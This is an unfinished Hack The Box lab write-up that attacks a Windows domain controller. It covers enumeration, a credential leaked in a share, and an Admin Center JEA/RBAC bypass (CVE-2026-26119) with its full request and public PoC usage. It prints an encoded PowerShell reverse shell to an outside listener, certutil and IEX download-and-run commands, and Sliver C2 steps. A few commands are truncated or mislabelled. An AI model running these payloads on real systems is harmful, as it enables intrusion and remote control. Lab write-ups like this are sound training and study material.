---
title: DanglingTree
type: htb-writeup
source: Hack The Box
platform: Windows
difficulty: Medium
status: in-progress
completion: incomplete
tags: [htb, writeup, windows, incomplete]
---

# DanglingTree

![DanglingTree machine card|139](images/danglingtree-01-machine-card.png)

- Difficulty: Medium
- Platform: Windows

Target: `danglingtree.htb` (10.129.138.55) — add to `/etc/hosts` first.

## Credentials & users found

Domain: `danglingtree.htb` (DC: `dc.danglingtree.htb`)

| User | Password | Source | Notes |
| --- | --- | --- | --- |
| `anderson.w` | `R3dT3am@Acc3ss#01` | RoE PDF in `IT` share | Foothold account (RID 2601); `Remote Management Users`; `CREATE_CHILD` on `_msdcs` ADIDNS |
| `guest` | *(blank)* | Anonymous SMB | Reads `IT`/`IPC$` shares that null auth could not |
| `svc_mail` | — | RID brute | Service account; likely Kerberoastable; owns `MailService.exe` (port 17017) |
| `jake.h` | — | RID brute | — |
| `noah.b` | — | RID brute | — |
| `alex.o` | — | RID brute | — |

Progress checklist:

- [ ] `anderson.w` — password recovered (`R3dT3am@Acc3ss#01`), validated on SMB/LDAP
- [ ] `guest` — anonymous/guest SMB access confirmed
- [ ] `svc_mail` — crack Kerberoast hash / find password
- [ ] `jake.h` — password unknown
- [ ] `noah.b` — password unknown
- [ ] `alex.o` — password unknown
- [ ] Administrator / Domain Admin — objective (OBJ-01), not yet reached

## nmap

```bash
sudo nmap -Pn -T5 -sV -p- danglingtree.htb -oA nmap
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-27 11:41:00Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows AD LDAP (Domain: danglingtree.htb, Site: Default-First-Site-Name)
443/tcp   open  ssl/https?
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows AD LDAP (Domain: danglingtree.htb)
3268/tcp  open  ldap          Microsoft Windows AD LDAP (Global Catalog)
3269/tcp  open  ssl/ldap      Microsoft Windows AD LDAP (Global Catalog, SSL)
3389/tcp  open  ms-wbt-server (RDP)
6600/tcp  open  ssl/mshvlm?   HTTP 403 Forbidden; ASP.NET Core; WAC-SESSION cookie (Office/Web Apps)
9389/tcp  open  mc-nmf        .NET Message Framing (AD Web Services)
49664+    open  msrpc         Microsoft Windows RPC (dynamic range)

Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Observations:
- **This is a Domain Controller** (`Host: DC`): DNS 53, Kerberos 88, LDAP 389/636, Global Catalog 3268/3269, kpasswd 464, ADWS 9389. Domain is `danglingtree.htb`.
- **80** — IIS 10.0; enumerate the web app for an initial foothold / usernames.
- **6600 (ssl)** — ASP.NET Core app returning `403 Forbidden` with `WAC-SESSION`/`.AspNetCore.Antiforgery` cookies. `WAC` = Office Web Apps / Web Application Companion — worth a closer look over HTTPS.
- **445** — SMB open; try anonymous/guest shares and user enumeration (RID cycling).
- **No OS/host details leaked via RDP (3389)**; the box is `-Pn` reachable (ping blocked).

Next: add `danglingtree.htb` to `/etc/hosts`, then enumerate 80 (web) and 445 (SMB) for creds/usernames before touching Kerberos.

## Enumeration

### SMB (445) — anonymous access

Vhost fuzzing on 80 found nothing (every `Host: FUZZ.danglingtree.htb` returned the same default page, size 703 — filtered with `-fs 703`, no real vhosts). Pivoted to SMB.

Null session binds but **cannot** enumerate shares:

```bash
nxc smb danglingtree.htb -u '' -p '' --shares
# [*] Windows 11 / Server 2025 Build 26100 (name:DC) (domain:danglingtree.htb) (signing:True) (Null Auth:True)
# [+] danglingtree.htb\:
# [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

Anonymous `smbclient -L` still lists the share names — note the non-default `IT` share:

```bash
smbclient -L //danglingtree.htb/ -N
#   IT        Disk
#   NETLOGON  Disk   Logon server share
#   SYSVOL    Disk   Logon server share
```

The **guest** account reads what null could not — `IT` is READ:

```bash
nxc smb danglingtree.htb -u 'guest' -p '' --shares
# IPC$   READ   Remote IPC
# IT     READ
```

Lesson: null != guest != anonymous-list — test all three (see [Active Directory reference](../../OSCP/Reference/Active-Directory.md#anonymous-smb-try-null-and-guest-and-cross-check-tools)).

Next: pull the `IT` share contents and RID-brute a userlist.

```bash
smbclient //danglingtree.htb/IT -U 'guest%' -c 'recurse ON; prompt OFF; mget *'
nxc smb danglingtree.htb -u 'guest' -p '' --rid-brute 10000 | grep SidTypeUser
```

### IT share — credentials in the RoE PDF

The `IT` share held `DanglingTree_RoE_Assessment.pdf` (a 12-page "Rules of Engagement" document). Section 3 "Provided Credentials" hands over a low-privileged domain account:

```
Domain:   danglingtree.htb
Username: anderson.w
Password: R3dT3am@Acc3ss#01
Account:  Standard Domain User (Low-Privileged)
```

This matches `DANGLINGTREE\anderson.w` (RID 2601) from the RID brute. Other intel from the PDF worth noting:

- **Objective OBJ-01:** escalate from `anderson.w` to Domain Admin — that is the whole box.
- In-scope techniques listed: LDAP/Kerberos enum, AS-REP roasting, Kerberoasting, ACL/DACL abuse (WriteDACL, GenericAll, GenericWrite), delegation abuse (unconstrained/constrained/RBCD), BloodHound collection.
- DC is `dc.danglingtree.htb`.

Lesson: a readable file share (even "just" a PDF) is a credential source — always pull and read every document, not just scripts/configs.

## Foothold

### Shell on the DC via Windows Admin Center (port 6600)

WAC runs on 6600 and exposes a PowerShell API: `POST /api/services/WinREST/PowerShell/nodes/dc/invokeCommand`. The in-browser terminal is locked down (JEA + RBAC), but the raw API can be driven directly through a proxy (Caido/Burp) to break out. anderson.w is in `Remote Management Users`, which is enough to reach WAC even though the WinRM port (5985) is firewalled.

> [!info] Background — CVE-2026-26119 (WAC remote privesc)
> Windows Admin Center is a browser-based .NET/Kestrel management gateway that exposes REST endpoints for privileged actions. The `.../PowerShell/nodes/<node>/invokeCommand` endpoint runs PowerShell on the managed node — that authenticated code-execution endpoint is what we abuse here (each request re-sends the `WAC-SESSION` cookie + anti-forgery/`x-xsrf-token`, so keep them intact when replaying).
> The full CVE-2026-26119 (Andrea Pierini / Semperis, patched Feb 2026) chains this with **authentication reflection**: a low-priv user coerces machine auth (e.g. DCOM/ADCSCoerce on a WAC+AD CS host) and reflects it back to WAC for `NT AUTHORITY\SYSTEM` -> a Golden Certificate. Kestrel didn't enforce EPA/channel binding, so reflection worked (Server 2025 / 11 24H2 enforce EPA via HTTP.SYS natively — hence `ACCESS DENIED` there). Fix: CBT enforced in HTTP.SYS (CVE-2026-20929, Jan 2026) + WAC `HttpServerChannelBindProperty` (CVE-2026-26119, Feb 2026). Mitigation short of patching was uninstalling WAC.
> On this box we only use the authenticated RCE half; the privesc to Administrator goes via the separate ADIDNS/cert path below. Ref: [Semperis write-up](https://www.semperis.com/blog/what-you-need-to-know-windows-admin-center-remote-privilege-escalation-cve-2026-26119/).

#### How CVE-2026-26119 works

| Field | Value (NVD / MSRC) |
| --- | --- |
| Description | *"Improper authentication in Windows Admin Center allows an authorized attacker to elevate privileges over a network."* |
| CWE | CWE-287 (Improper Authentication) |
| CVSS 3.1 | 8.8 HIGH — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| Affected | Windows Admin Center 1809.0 ≤ version < 2.6.4 |
| Fixed in | WAC 2.6.4 (release 2511, Dec 2025); published 2026-02-17 |
| Credit | Andrea Pierini (Semperis) |

**The component.** Windows Admin Center is a browser-based management gateway built on .NET / Kestrel. It listens on HTTPS (6600 here) and exposes REST endpoints that perform privileged actions on the machines it manages ("nodes"). The gateway itself runs as a high-privileged service (`NT AUTHORITY\SYSTEM` / the gateway service account), so anything that reaches its back-end runs above the calling user.

**The flaw (full chain — what Microsoft patched).** Kestrel did **not enforce Extended Protection for Authentication (EPA / channel binding)** on the WAC listener. Without channel binding, a Windows authentication exchange isn't tied to the TLS channel it arrived on, so an attacker can **reflect** authentication:

1. A low-privileged user coerces a machine/service account to authenticate outbound (e.g. DCOM or AD CS coercion against a host that runs both WAC and AD CS).
2. That inbound NTLM/Negotiate auth is **relayed/reflected back into the WAC gateway**. Because WAC never checked that the auth was bound to its own TLS channel, it accepts it as a legitimate login.
3. The reflected session authenticates as the high-privileged gateway identity (up to `SYSTEM`), letting the attacker drive privileged WAC actions — e.g. request a **Golden Certificate** from the integrated CA for full domain compromise.

This is why it's classed as **improper authentication / elevation of privilege**, not "just" code execution: the server trusts an authentication it should have rejected.

**The half used on this box (authenticated RCE).** DanglingTree hands you a valid low-priv login (`anderson.w`), so the reflection step isn't needed. We abuse the already-authenticated privileged endpoint directly:

- `POST /api/services/WinREST/PowerShell/nodes/<node>/invokeCommand` runs PowerShell on the node via the gateway service account.
- The UI wraps this in **JEA + RBAC** (a constrained PowerShell endpoint and a role check), but those gates are enforced client-side / by header & body fields the client sets — so changing the `x-ms-sme-jea-endpoint` header to the default full-language endpoint and emptying the RBAC-gated `module` makes the gateway run arbitrary `script` with its own privileges. That's the missing server-side authorization the fix closes.

**Why it failed on patched hosts.** Server 2025 / Windows 11 24H2 enforce EPA in HTTP.SYS natively, so the reflection step returns `ACCESS DENIED` there. Microsoft's fixes: CBT enforced in HTTP.SYS (CVE-2026-20929, Jan 2026) and WAC's own `HttpServerChannelBindProperty` (this CVE, Feb 2026). Short-term mitigation before patching was uninstalling WAC.

Log into 'https://danglingtree.htb:6600/' as `DANGLINGTREE\anderson.w`, open the `dc` node's PowerShell, run any command so the proxy captures the request, then send it to Replay/Repeater. Three edits turn it into unrestricted RCE:

1. **Escape JEA** — change the `x-ms-sme-jea-endpoint` header from the restricted WAC config to the default full one:
   ```
   x-ms-sme-jea-endpoint: http://schemas.microsoft.com/powershell/Microsoft.PowerShell
   ```
   (The restricted `microsoft.sme.powershell` config isn't even registered -> `Cannot find ... session configuration`. The default `Microsoft.PowerShell` endpoint is full-language.)
2. **Drop the gated module** — empty `command` and `module` in the body. The original `module: Microsoft.SME.ServerManager` is RBAC-blocked (`This operation was blocked by role based access control settings`); with it empty, WAC just runs your `script`.
3. **Put the payload in `script`** — keep the `x-xsrf-token` header and cookies intact (they authorize the call).

Confirm RCE with a harmless test first (`"script": "whoami"`): a `200` with `"results": ["danglingtree\\anderson.w"]` means the JEA/RBAC bypass worked.

Working request body (reverse shell as `script`; listener `rlwrap nc -lvnp 1337`):

```json
POST /api/services/WinREST/PowerShell/nodes/dc/invokeCommand
x-ms-sme-jea-endpoint: http://schemas.microsoft.com/powershell/Microsoft.PowerShell
x-xsrf-token: <keep from captured request>
Cookie: <keep from captured request>

{
  "properties": {
    "script": "powershell.exe -nop -w hidden -EncodedCommand <UTF16LE-BASE64-REVSHELL>",
    "command": "",
    "module": "",
    "state": "ready",
    "useInProcRunspace": false,
    "invokeMode": "Polling"
  }
}
```

The HTTP response hangs/polls while the shell lands on the listener as `danglingtree\anderson.w` on `DC`. Build the `<UTF16LE-BASE64-REVSHELL>` with [msfvenom -> -EncodedCommand](../../OSCP/Reference/Metasploit.md#powershell-payload-to--encodedcommand).

#### PoC script (automated — same endpoint)

Instead of the manual Burp replay, the public PoC [`r3vpwnx/CVE-2026-26119`](https://github.com/r3vpwnx/CVE-2026-26119) (`wac_rce.py`) does the login + `invokeCommand` call for you. It logs in at `/api/user/login` (fetches the server RSA JWK, encrypts the cred packet with RSA-OAEP), then POSTs your PowerShell to `/api/services/WinREST/PowerShell/nodes/<node>/invokeCommand`.

```bash
pip install requests cryptography

# whoami test — set the node name to match the target (this box = dc)
WAC_BASE=https://danglingtree.htb:6600 python3 wac_rce.py 'anderson.w' 'R3dT3am@Acc3ss#01' 'whoami'
```

Edit the script's invoke path to `nodes/dc` for DanglingTree. For a reverse shell, encode a PowerShell TCP revshell as UTF-16LE base64 and run it through `-enc`:

```bash
iconv -t utf-16le revshell.ps1 | base64 -w 0 > revshell.b64
nc -nlvp 4444    # listener
WAC_BASE=https://danglingtree.htb:6600 python3 wac_rce.py 'anderson.w' 'R3dT3am@Acc3ss#01' \
  "Start-Process powershell -WindowStyle Hidden -ArgumentList '-nop -enc $(cat revshell.b64)'"
```

Args: `argv[1]` user, `argv[2]` password (or `WAC_PASS` env), `argv[3]` PowerShell command (default `whoami`). Affected: WAC 1809.0 to < 2.6.4 (fixed in 2.6.4 / version 2511). Author: Dilanka Kaushal Hewage (r3vpwnx).

> The PoC covers only the **authenticated RCE** (same JEA/RBAC-bypassed endpoint as the manual method above). It does not implement the authentication-reflection → SYSTEM chain from the Semperis research.

Lessons:
- A restricted web/management console (WAC, JEA) is often only restricted in the **UI** — drive the underlying **API** directly and the server-side authz can be weaker (change the JEA endpoint, strip the gated module).
- `Remote Management Users` membership can grant WAC access even when the WinRM port is closed.

### Validate the credential

```bash
nxc smb danglingtree.htb -u 'anderson.w' -p 'R3dT3am@Acc3ss#01'
# [+] danglingtree.htb\anderson.w:R3dT3am@Acc3ss#01   -> valid domain user
```

Check the password policy before any spraying/roasting:

```bash
nxc smb danglingtree.htb -u 'anderson.w' -p 'R3dT3am@Acc3ss#01' --pass-pol
```

Key line: **`Account Lockout Threshold: None`** — no lockout, so spraying/brute-forcing is safe (can't lock accounts). Complexity is enforced (`Domain Password Complex: 1`), min length 7.

### Map the domain with BloodHound (as anderson.w)

The RID brute exposed AD CS-flavoured groups (`Cert_Managers`, `Helpdesk_Cert_Support`, `Template_Editors`, `DevOps_PKI`, `Cert Publishers`) plus `svc_mail` (likely Kerberoastable) and `Windows Admin Center CredSSP` (ties to port 6600 WAC). Collect data and look for the ACL/cert path to DA:

```bash
nxc ldap danglingtree.htb -u 'anderson.w' -p 'R3dT3am@Acc3ss#01' --bloodhound -c all --dns-server 10.129.138.55
# or:
bloodhound-python -u 'anderson.w' -p 'R3dT3am@Acc3ss#01' -d danglingtree.htb -ns 10.129.138.55 -c all --zip
```

### Users harvested (RID brute)

```
jake.h
svc_mail
noah.b
alex.o
anderson.w
```

## Privilege escalation

### whoami — identity and group membership

```bash
nxc ldap danglingtree.htb -u 'anderson.w' -p 'R3dT3am@Acc3ss#01' -M whoami
```

```text
Distinguished Name: CN=anderson.w,OU=External,OU=Contractors,DC=danglingtree,DC=htb
Member of: CN=Remote Management Users,CN=Builtin,DC=danglingtree,DC=htb
User SID: S-1-5-21-4220238332-57023728-1129110646-2601
Password Never Expires: Yes
```

### The real edge: ADIDNS CREATE_CHILD (this is the box)

`nxc -M daclread` could not target the cert groups by name (`Target SID not found in LDAP` — anderson.w learned the names via RID/SAMR, not LDAP read). The one-shot that worked was **bloodyAD**:

```bash
bloodyad --host dc.danglingtree.htb -d danglingtree.htb -u anderson.w -p 'R3dT3am@Acc3ss#01' get writable
```

```text
CN=S-1-5-11,CN=ForeignSecurityPrincipals,...              WRITE   (Authenticated Users FSP - useless)
CN=anderson.w,OU=External,OU=Contractors,...              WRITE   (self - minor)
DC=_msdcs.danglingtree.htb,CN=MicrosoftDNS,DC=ForestDnsZones,...   CREATE_CHILD   <-- the path
```

anderson.w holds **`CREATE_CHILD` on the `_msdcs` ADIDNS partition** -> she can create DNS records as an authenticated user. This matches the box name: **DanglingTree = a dangling DNS record**. Every standard AD path above was walled off on purpose to force this ADIDNS route.

Note: `-M dns-nonsecure` reported no zones allowing *anonymous* updates — irrelevant here, because the `CREATE_CHILD` ACE grants the write as an **authenticated** user (secure dynamic update).
### Connecting to Windows Admin Center (6600)

Port 6600 is the Windows Admin Center (WAC) gateway — the browser entry point for the API abuse in [Shell on the DC via Windows Admin Center](#shell-on-the-dc-via-windows-admin-center-port-6600).

- **URL:** `https://danglingtree.htb:6600/` 
- **Credentials** (from the RoE PDF in the `IT` share), entered at the WAC sign-in prompt in `DOMAIN\user` form:
  - Username: `DANGLINGTREE\anderson.w`
  - Password: `R3dT3am@Acc3ss#01`
- anderson.w is in **`Remote Management Users`**, which is what grants her the WAC session even though WinRM (5985) is firewalled.

![[Pasted image 20261127013730.png]]

![[Pasted image 20261213180316.png]]

https://www.cve.org/CVERecord?id=CVE-2026-26119
https://github.com/r3vpwnx/CVE-2026-26119/blob/main/README.md

Open the `dc` node's PowerShell and run any command through a proxy (Caido/Burp). We can capture the `POST .../invokeCommand` request and adjust the payload — swap the JEA header, empty the module, and drop our command in `script` — to turn it into RCE. Full request details in the [Foothold section](#shell-on-the-dc-via-windows-admin-center-port-6600).


![[Pasted image 20261127020049.png]]

### Catching the shell


```bash
nc -lvp 1337
```

![[Pasted image 20261213232631.png]]

~~~powershell

powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA1AC4AMgAzADEAIgAsADEAMwAzADMAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA
~~~

### PowerUP.ps1

```
bash
certutil -urlcache -split -f "http://10.10.15.231:8000/PowerUp.ps1" PowerUp.ps1
IEX(IWR http://10.27.210.43:8000/PowerUp.) -UseBasicParsing  
```

### MailService discovery through CLI

~~~
Get-CimInstance Win32_Service | Where-Object {$_.ProcessId -eq 1876} | Select-Object Name,DisplayName,State,StartMode,PathName,ProcessId
~~~

Enumerated the target's listening sockets from the selected callback:

```text
[127.0.0.1] sliver (UNCOMFORTABLE_ROSTRUM) > netstat -T -u -l -n
```

Then narrowed the listing to TCP:

```text
netstat -T -l -n
```

`-T` selects TCP, `-u` includes UDP, `-l` requests listeners, and `-n` keeps addresses numeric. Sliver also displays the owning PID and process name. Relevant rows from the observed output:

```text
Protocol  Local Address    Foreign Address  State   PID/Program Name
tcp       0.0.0.0:17017    0.0.0.0:0        LISTEN  7868/MailService.exe
tcp       127.0.0.1:25     0.0.0.0:0        LISTEN  7868/MailService.exe
tcp       127.0.0.1:110    0.0.0.0:0        LISTEN  7868/MailService.exe
tcp       127.0.0.1:143    0.0.0.0:0        LISTEN  7868/MailService.exe
tcp       127.0.0.1:587    0.0.0.0:0        LISTEN  7868/MailService.exe
tcp       127.0.0.1:5222   0.0.0.0:0        LISTEN  7868/MailService.exe
```

This exposed a mail-service lead that was absent from the earlier external Nmap results: **TCP 17017 belongs to PID 7868, `MailService.exe`**. The same PID owns five additional loopback listeners. These observations motivated investigating the suspected SmarterMail service; the executable name alone does not confirm the product, version, or a vulnerability.

### Confirm port 17017 with Windows netstat

Cross-checked the Sliver listing using the target's native Windows command:

```text
execute -o -- cmd.exe /c "netstat -ano | findstr :17017"
```

Observed result:

```text
TCP    0.0.0.0:17017    0.0.0.0:0    LISTENING    7868
TCP    [::]:17017       [::]:0       LISTENING    7868
```

Windows independently confirms **PID 7868** listening on port **17017** for both IPv4 and IPv6. Sliver's process-name column supplies the mapping to `MailService.exe`. To recheck that mapping after a restart, use the current PID from `netstat`:

```text
execute -o -- tasklist.exe /FI "PID eq 7868"
```

The `tasklist` command is a follow-up verification step; its output has not been supplied yet.

**Binding matters:** `0.0.0.0:17017` and `[::]:17017` mean all IPv4/IPv6 interfaces, not loopback-only. The other listed mail-service ports bind specifically to `127.0.0.1`. A local listener does not prove external reachability: firewall rules can still block connections. The supplied evidence does not establish why 17017 was absent from the earlier scan.

### Seatbelt memory only:
~~~
IEX(IWR -UseBasicParsing http://10.10.15.231:8888/Invoke-Seatbelt.ps1); Invoke-Seatbelt -Command "-group=system"
~~~

### Forward the service to Kali with Chisel

Use this as the Sliver equivalent of the described Chisel forward, from a live selected session (`portfwd add --bind 127.0.0.1:17017 --remote 127.0.0.1:17017`).

Connection path:

```text
Kali / Sliver client 127.0.0.1:17017 -> Sliver session -> DC 127.0.0.1:17017
```

In a Kali terminal, test TCP connectivity:

```bash
nc -nv 127.0.0.1 17017
```

Then configure the service client to connect to `127.0.0.1:17017`. A successful connection checks tunnel reachability; it does not identify the application protocol or version. Do not assume this port serves HTTP. Keep the Sliver client and session running; remove the forward with `portfwd rm --id <ID>` when finished.

**Status:** listener discovery and native `netstat` confirmation are observed. Forward creation and the Kali connection test are documented next steps, with no successful output supplied yet. See the [Sliver forwarding notes](../../OSCP/Reference/Sliver.md#reach-one-internal-service).

![[Pasted image 20261127202924.png|1108]]

